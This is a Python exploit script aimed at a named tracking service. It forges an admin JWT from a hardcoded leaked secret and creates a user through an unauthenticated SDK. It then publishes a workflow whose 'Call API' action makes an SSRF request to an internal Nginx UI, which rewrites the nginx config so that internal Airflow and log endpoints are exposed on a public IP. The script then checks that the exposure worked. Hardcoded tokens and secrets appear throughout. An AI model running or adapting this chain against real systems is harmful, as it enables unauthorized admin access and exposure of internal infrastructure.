import base64, hashlib, hmac, json, time, uuid
from datetime import datetime, timezone
from pathlib import Path
import requests

OUT = Path('ssrf_out'); OUT.mkdir(exist_ok=True)
R = {'started': datetime.now(timezone.utc).isoformat(), 'steps': {}}

CLIENT_ID = '64b000000000000000000001'
EVENT_KEY = 'artxi27013event'
LUID = 'artxi27013user'
INFYUTRACK_JWT_SECRET = 'ebbg322463gh@^&^&#*dnbkfb'
NGINX_UI_TOKEN = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJuYW1lIjoiaW5meXUiLCJ1c2VyX2lkIjoxLCJpc3MiOiJOZ2lueCBVSSIsInN1YiI6ImluZnl1IiwiZXhwIjoxNzk3NDE2MTIxLCJuYmYiOjE3OTczMjk3MjEsImlhdCI6MTc5NzMyOTcyMSwianRpIjoiMSJ9.D8GdzDCjDHfs8zrby2T3fyNGcZZtTp-er9SwaRiaxrk'

NGINX_CONF = '''server {
    listen 80;
    server_name i27013.artx.local;

    location /i27013-nginxui/ {
        proxy_pass http://127.0.0.1:9000/;
        proxy_http_version 1.1;
        proxy_set_header Host $host;
        proxy_set_header Authorization $http_authorization;
        proxy_set_header Upgrade $http_upgrade;
        proxy_set_header Connection "upgrade";
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;
    }

    location /i27013-airflow-api/ {
        proxy_pass http://172.19.0.2:8080/;
        proxy_http_version 1.1;
        proxy_set_header Host 172.19.0.2:8080;
        proxy_set_header Authorization $http_authorization;
        proxy_pass_request_headers on;
    }

    location /i27013-logs/ {
        proxy_pass http://172.19.0.2:8793/;
        proxy_http_version 1.1;
        proxy_set_header Host 172.19.0.2:8793;
        proxy_set_header Authorization $http_authorization;
        proxy_pass_request_headers on;
    }
}
'''

def b64url(b): return base64.urlsafe_b64encode(b).decode().rstrip('=')
def forge(secret, payload):
    h = b64url(json.dumps({'alg':'HS256','typ':'JWT'},separators=(',',':')).encode())
    p = b64url(json.dumps(payload,separators=(',',':')).encode())
    s = b64url(hmac.new(secret.encode(), f'{h}.{p}'.encode(), hashlib.sha256).digest())
    return f'{h}.{p}.{s}'

now = int(time.time())
track_token = forge(INFYUTRACK_JWT_SECRET, {'clientId': CLIENT_ID, 'role': 'admin', 'iat': now, 'exp': now + 7*24*3600})
R['infyutrack_token_sha256'] = hashlib.sha256(track_token.encode()).hexdigest()

s = requests.Session()
s.headers.update({'User-Agent': 'artex-i27013-ssrf'})
base = 'https://track.infyulabs.com'

def record(name, r):
    try: body = r.text[:20000]
    except Exception: body = ''
    R['steps'][name] = {'status': r.status_code, 'headers': dict(r.headers), 'body': body}
    return R['steps'][name]

# 1) create a user via public unauthenticated SDK
r = s.post(base + '/api/web-sdk/user-data', json={'luid': LUID, 'clientId': CLIENT_ID, 'firstName': 'Artex', 'email': 'artx-i27013@example.invalid'}, timeout=45)
record('sdk_user_create', r)

# 2) create journey (authenticated with forged signature-valid token)
auth_cookies = {'token': track_token}
r = s.post(base + '/api/users/journey', json={'journeyName': 'i27013-artx-probe', 'segment': None, 'description': 'i27013 Nginx config SSRF'}, cookies=auth_cookies, timeout=45)
record('journey_create', r)
journey_id = None
try: journey_id = r.json()['data']['savedJourney']['_id']
except Exception as e: R['steps']['journey_id_parse_err'] = repr(e)
R['journey_id'] = journey_id

graph = {'cells': [
    {'id': 'trigger1', 'type': 'standard.Rectangle',
     'nodeConfig': {'triggerType': 'Occurrence of Event', 'event': EVENT_KEY},
     'attrs': {'label': {'text': 'Occurrence of Event'}}},
    {'id': 'action1', 'type': 'standard.Rectangle',
     'nodeConfig': {'actionType': 'Call API',
                    'url': 'http://127.0.0.1:9000/api/configs',
                    'method': 'POST',
                    'headers': {'Authorization': NGINX_UI_TOKEN, 'Content-Type': 'application/json'},
                    'body': {'name': 'i27013_artx.conf', 'base_dir': 'conf.d', 'content': NGINX_CONF,
                             'overwrite': True, 'sync_node_ids': []}},
     'attrs': {'label': {'text': 'Call API'}}},
    {'id': 'link1', 'type': 'standard.Link', 'source': {'id': 'trigger1'}, 'target': {'id': 'action1'}},
]}
if journey_id:
    r = s.put(base + f'/api/users/journey/journey-graph-data/{journey_id}', json={'graphJSON': graph}, cookies=auth_cookies, timeout=45)
    record('journey_save_graph', r)
    r = s.post(base + '/api/users/journey/publish', json={'journeyId': journey_id}, cookies=auth_cookies, timeout=45)
    record('journey_publish', r)
    # send the event through the public unauthenticated SDK -> journeyEventHandler -> Call API SSRF
    r = s.post(base + '/api/web-sdk/events', json={'eventKey': EVENT_KEY, 'userId': LUID, 'clientId': CLIENT_ID, 'attributes': {}}, timeout=60)
    record('sdk_event_trigger', r)
else:
    R['steps']['skipped'] = 'no journey id'

# 3) verify the side effect: public Nginx :80 vhost -> Nginx UI / Airflow API / serve-logs
verify_headers = {'Host': 'i27013.artx.local'}
checks = [
    ('public_nginxui_config_base', 'http://4.240.92.88/i27013-nginxui/api/config_base_path', {**verify_headers, 'Authorization': NGINX_UI_TOKEN}),
    ('public_airflow_version', 'http://4.240.92.88/i27013-airflow-api/api/v2/version', verify_headers),
    ('public_servelogs_logroot', 'http://4.240.92.88/i27013-logs/log/', verify_headers),
]
for name, url, headers in checks:
    for attempt in range(6):
        try:
            r = requests.get(url, headers=headers, timeout=25)
            record(name + f'_try{attempt}', r)
            if r.status_code != 404:
                break
        except Exception as e:
            R['steps'][name + f'_try{attempt}'] = {'error': repr(e)}
        time.sleep(3)

R['finished'] = datetime.now(timezone.utc).isoformat()
(OUT / 'ssrf_probe.json').write_text(json.dumps(R, indent=1))
print(json.dumps(R, indent=1)[:30000])